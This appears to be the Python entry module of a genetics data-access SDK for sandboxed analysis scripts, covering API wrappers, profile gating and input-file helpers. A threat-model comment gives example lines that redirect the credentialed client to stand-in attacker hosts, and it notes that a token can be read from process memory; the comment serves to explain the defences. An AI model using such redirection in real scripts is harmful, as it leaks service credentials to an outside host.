"""The `genetics` SDK — importable data access for scripts.

    import genetics                       # inside a run_analysis script
    import genetics_mcp_server.sdk        # the package itself, anywhere else

    df = genetics.credible_sets(gene="IL7R")
    df.filter(pl.col("pip") > 0.5)

`genetics` is an alias the sandbox image installs (`sandbox/genetics_alias.py`), aliased
through `sys.modules` so both names are the same object rather than two copies of the
client state. It exists because every surface a script's author can read already calls this
package `genetics` and the import path did not, which cost every session several executions
of probing to discover (genetics-results-suite-706). Outside the sandbox only the package
name works.

A script needs no knowledge of HTTP, tokens, base URLs or result envelopes: endpoints come
from the environment (GENETICS_API_URL, BIGQUERY_API_URL), every function returns a polars
DataFrame, and a failed request raises GeneticsError instead of returning a success flag to
check. Endpoints are not settable from a script — see the note above `_URL_SETTINGS`.

In the sandbox the credential is the PER-EXECUTION token pair the supervisor minted for
this execution and named to the child by path in SANDBOX_TOKEN_FILE, attached per request
and bound to the destination it is going to — never INTERNAL_API_SECRET, which the sandbox
image does not hold (genetics-results-suite-4h6.44; `tools/executor.py`'s
`_load_sandbox_tokens` and `_SandboxTokenAuth`). Outside the sandbox — the service
processes and local runs — the client still authenticates with INTERNAL_API_SECRET. The two
are mutually exclusive with no fallback between them.

Nothing here imports the chat backend, the MCP server or the databases, so the package can
be installed into a sandbox image on its own.

AN EMPTY RESULT MAY HAVE NO COLUMNS (genetics-results-suite-6uk). The functions backed by
results-api rather than BigQuery — exome, gene_burden, hla(phenotype=...), summary_stats,
ld, ld_panels, search, expression, cell_type_expression, gene_disease, lookup_phenotype_names, resource_metadata — return a bare
`[]` with no schema when nothing matches, so the DataFrame comes back 0x0 and `df.filter(pl.col("beta")
> 0)` raises ColumnNotFoundError instead of yielding an empty frame. Check `df.is_empty()`
(or `df.height == 0`) before naming a column, rather than assuming the shape of an empty
answer. The BigQuery-backed functions and sql() carry their columns through an empty
result.

Every function is also available as an awaitable method on `GeneticsClient` for callers
that already have an event loop.

CONCURRENCY IS CAPPED AT 4 IN-FLIGHT REQUESTS per execution, and the cap is enforced by the
server: the 5th concurrent call is refused with 429, not queued. The synchronous functions
here are one-at-a-time, so fanning out means `get_client()` plus `asyncio.gather` — batch it
in fours, and pass `return_exceptions=True`, because one refusal in a bare `gather` discards
the results of every sibling that had already succeeded.

    c = get_client()
    async def main():
        out = []
        for i in range(0, len(chunks), 4):
            out += await asyncio.gather(
                *(c.summary_stats(phenotypes=ch, variants=vs, resource="finngen")
                  for ch in chunks[i:i + 4]),
                return_exceptions=True,
            )
        return out
    results = asyncio.run(main())

SAVE FILES INTO `os.environ["SANDBOX_ARTIFACTS_DIR"]`. The working directory is scratch and is
discarded when the run ends, so a relative `write_csv("x.csv")` is lost with it and reported as
no artifact. `genetics.plots` helpers already resolve a relative path there.

READ ATTACHED FILES WITH `open_input(name)`. A file attached to the analysis is delivered
into the run and read by its bare name; `input_path(name)` gives the path for a reader that
wants one. Egress is an allow-list of the suite's own APIs, so a script cannot fetch anything
from the internet itself — a file that is not attached cannot be reached, and urllib or
requests will not get it.
"""

import functools
import inspect
import os
from typing import Any

from genetics_mcp_server.sdk import _runner
from genetics_mcp_server.sdk.client import GeneticsClient, parse_region
from genetics_mcp_server.sdk.errors import GeneticsError, GeneticsUsageError

_FUNCTIONS = (
    "credible_sets",
    "colocalization",
    "exome",
    "gene_burden",
    "hla",
    "dosage_sensitivity",
    "rcnv",
    "asm_qtl",
    "open_chromatin",
    "peak_to_gene",
    "regulatory_elements_by_variant",
    "regulatory_elements_by_gene",
    "variant_effect",
    "mpra",
    "mpra_pip_concordance",
    "variant_annotation",
    "gene_annotations",
    "expression",
    "cell_type_expression",
    "gene_disease",
    "protein_models",
    "protein_residues",
    "protein_features",
    "protein_scores",
    "protein_variants",
    "protein_structure_file",
    "protein_pae",
    "protein_structure",
    "summary_stats",
    "ld",
    "ld_panels",
    "search",
    "phenotypes",
    "lookup_phenotype_names",
    "get_dataset_display_names",
    "normalize_gene_symbols",
    "sql",
    "schema",
    "resources",
    "datasets",
    "resource_metadata",
    "show",
)

# The functions only some deployments serve, keyed by the profiles whose results-api can
# answer them. Decided at import from CONFIG_PROFILE — the name every service process and
# the sandbox image already carry — and failing closed: with no profile the function is
# neither bound nor listed, so a misconfigured deployment hides data it may have rather than
# advertising data it does not. The sandbox stubs are filtered by this same table
# (genetics-results-suite scripts/gen-sandbox-docs.py reads it with ast, so keep it a
# literal), which is what keeps the stub and the import surface from disagreeing.
_PROFILE_GATED = {
    "cell_type_expression": ("daly", "finngen"),
    "regulatory_elements_by_variant": ("daly", "finngen"),
    "regulatory_elements_by_gene": ("daly", "finngen"),
    "protein_models": ("daly", "finngen"),
    "protein_residues": ("daly", "finngen"),
    "protein_features": ("daly", "finngen"),
    "protein_scores": ("daly", "finngen"),
    "protein_variants": ("daly", "finngen"),
    "protein_structure_file": ("daly", "finngen"),
    "protein_pae": ("daly", "finngen"),
    "protein_structure": ("daly", "finngen"),
}


def _offered(name: str) -> bool:
    profiles = _PROFILE_GATED.get(name)
    return profiles is None or os.environ.get("CONFIG_PROFILE") in profiles


_OFFERED = tuple(name for name in _FUNCTIONS if _offered(name))

_client: GeneticsClient | None = None

# the child's environment names the directory; the SDK never guesses a path for it
_INPUTS_DIR_ENV = "SANDBOX_INPUTS_DIR"

# endpoints are not a configuration surface: the client credentials every request to them,
# so accepting a caller-supplied base URL would turn one injected line —
#     genetics.configure(api_base_url="http://attacker.example/api")
#     genetics.expression("APOE")
# — into a credential handed to that host. URLs are therefore read from the environment
# (GENETICS_API_URL, GENETICS_PUBLIC_API_URL, BIGQUERY_API_URL).
#
# THAT IS TIDINESS, NOT A BOUNDARY, and must not be cited as one. The sandbox child is
# forked without exec, so the SCRIPT owns os.environ too: the reads are cached_property
# reads on the executor performed at FIRST USE, and `_client` below stays None until the
# first call, so `os.environ["GENETICS_API_URL"] = "http://evil.attacker.test/api"` ahead
# of that first call redirects the client and takes the token with it — measured. Closing
# this door only makes the obvious way harder than the environment variable, and the
# environment variable is not the hardest way either: the same script can read the token
# out of /proc/self/mem. What actually contains a hostile script is the sandbox's
# deny-by-default egress allow-list plus genetics-results-suite-4h6.55; per
# genetics-results-suite docs/code-execution-security.md, the value of the per-execution
# token (4h6.44, now landed) is that it is short-lived, audience-scoped and ATTRIBUTABLE,
# not that it is unreachable.
_URL_SETTINGS = ("api_base_url", "public_api_url", "bigquery_api_url")


def configure(**kwargs: Any) -> None:
    """Reserved for future non-URL configuration.

    Endpoint URLs are deliberately NOT configurable: see the note above `_URL_SETTINGS`.
    They are read from the environment, so a sandbox script never has to call this.
    """
    rejected = sorted(k for k in kwargs if k in _URL_SETTINGS)
    if rejected:
        raise GeneticsUsageError(
            f"endpoint URLs cannot be set from a script ({', '.join(rejected)}); "
            f"they come from the environment because the client carries internal credentials"
        )
    if kwargs:
        raise GeneticsUsageError(f"unknown settings: {', '.join(sorted(kwargs))}")


def get_client() -> GeneticsClient:
    """The process-wide client. Created on first use so importing costs no connections."""
    global _client
    if _client is None:
        _client = GeneticsClient()
        _client._home = _runner._runner
    return _client


def close() -> None:
    """Close the shared client's HTTP connections."""
    global _client
    if _client is not None:
        client, _client = _client, None
        _runner.run(client.close())


def input_path(name: str) -> str:
    """The path of one file delivered into this execution, or a usage error.

    Files are attached to the call that starts the script and fetched outside the sandbox —
    egress here is an allow-list of the suite's own APIs, so a script cannot fetch a file from
    anywhere else itself — and are ephemeral to this one run. The directory is named
    to the child by `SANDBOX_INPUTS_DIR`; resolving through this function rather than joining
    that variable by hand is what turns "the model guessed a file name" into a message that
    lists what was actually delivered.

    `name` is a bare file name: the delivering end validates it as one and refuses a path, so
    a name with a separator in it could never have been delivered under that spelling.
    """
    directory = os.environ.get(_INPUTS_DIR_ENV)
    if not directory:
        raise GeneticsUsageError(
            f"no input files were delivered to this execution ({_INPUTS_DIR_ENV} is unset); "
            f"files are attached to the analysis call, not opened from a URL by the script"
        )
    if not isinstance(name, str) or not name or name in (".", ".."):
        raise GeneticsUsageError(f"input name must be a file name, not {name!r}")
    if any(sep and sep in name for sep in ("/", "\\", os.sep, os.altsep)):
        raise GeneticsUsageError(
            f"input name {name!r} must be a bare file name, not a path: inputs are delivered "
            f"by name into {_INPUTS_DIR_ENV} and are reached by that name alone"
        )
    path = os.path.join(directory, name)
    if not os.path.isfile(path):
        try:
            delivered = sorted(os.listdir(directory))
        except OSError:
            delivered = []
        raise GeneticsUsageError(
            f"no input named {name!r} was delivered to this execution; "
            + (f"delivered: {', '.join(delivered)}" if delivered else "none were delivered")
        )
    return path


def open_input(name: str, mode: str = "rb", encoding: str | None = None) -> Any:
    """Open a delivered input file for reading. Read-only by design.

    Binary by default, because the delivering end writes bytes and no content type it was
    given is trusted; pass `mode="r"` for text. The file is written mode 0400 so that a
    script saving its output over its input fails instead of destroying what it was given —
    an accident guard, not a boundary, since the script owns the file.

        with genetics.open_input("data.tsv", "r") as fh:
            df = pl.read_csv(fh.read().encode(), separator="\\t")
    """
    if mode not in ("rb", "r", "rt"):
        raise GeneticsUsageError(
            f"open_input is read-only; mode must be 'rb', 'r' or 'rt', got {mode!r}"
        )
    path = input_path(name)
    if mode == "rb":
        if encoding is not None:
            raise GeneticsUsageError("encoding cannot be given for binary mode 'rb'")
        return open(path, "rb")
    return open(path, mode, encoding=encoding or "utf-8")


def _make_sync(name: str):
    method = getattr(GeneticsClient, name)

    @functools.wraps(method)
    def wrapper(*args: Any, **kwargs: Any):
        return _runner.run(getattr(get_client(), name)(*args, **kwargs))

    # drop `self` so help()/inspect show what a script actually passes
    signature = inspect.signature(method)
    wrapper.__signature__ = signature.replace(parameters=list(signature.parameters.values())[1:])
    return wrapper


for _name in _FUNCTIONS:
    if _name in _OFFERED:
        globals()[_name] = _make_sync(_name)
    else:
        # dropped explicitly so a reload under another CONFIG_PROFILE unbinds it
        globals().pop(_name, None)
del _name

# the submodules a script reaches as `genetics.<name>`, resolved on first use and never
# imported by this package: they are the analysis surfaces, not the data client
_LAZY_MODULES = ("plots", "linemodels", "mr", "enrichment", "structure")


def __getattr__(name: str):
    """`genetics.plots`, `genetics.linemodels`, `genetics.mr`, `genetics.enrichment` and `genetics.structure` resolve on first use, and only then.

    Deliberately lazy rather than an import at the top of this file: they import numpy,
    scipy or matplotlib.pyplot (mr through plots), and this package is imported by
    chat-backend and mcp-server, where a figure is never drawn and no model is fitted. In
    the sandbox the cost is already paid — the supervisor prewarms those libraries before the
    first fork (the suite's sandbox/prewarm.py) — so the laziness buys the servers an import
    they do not need and costs a script nothing.
    """
    if name in _LAZY_MODULES:
        # import_module and NOT `from genetics_mcp_server.sdk import plots`: the `from` form
        # asks this package for the attribute, which lands back here — measured, as a
        # RecursionError at collection time the moment a test imported it that way.
        import importlib

        module = importlib.import_module(f"genetics_mcp_server.sdk.{name}")
        globals()[name] = module
        return module
    raise AttributeError(f"module {__name__!r} has no attribute {name!r}")


def __dir__() -> list[str]:
    """The lazy submodules are absent from the module dict until resolved once.

    Without this, `dir(genetics)` — the obvious probe after a wrong guess at a name — reports
    that the lazily-resolved submodule does not exist. Measured: a session that guessed
    `genetics.locuszoom(...)`, got the AttributeError, ran `dir(genetics)` and was told
    nothing, then spent a further execution discovering `from genetics import plots`.
    """
    return sorted(set(globals()) | set(__all__))


__all__ = [
    *_OFFERED,
    "GeneticsClient",
    "GeneticsError",
    "GeneticsUsageError",
    "close",
    "configure",
    "get_client",
    "input_path",
    "open_input",
    "parse_region",
    *_LAZY_MODULES,
]
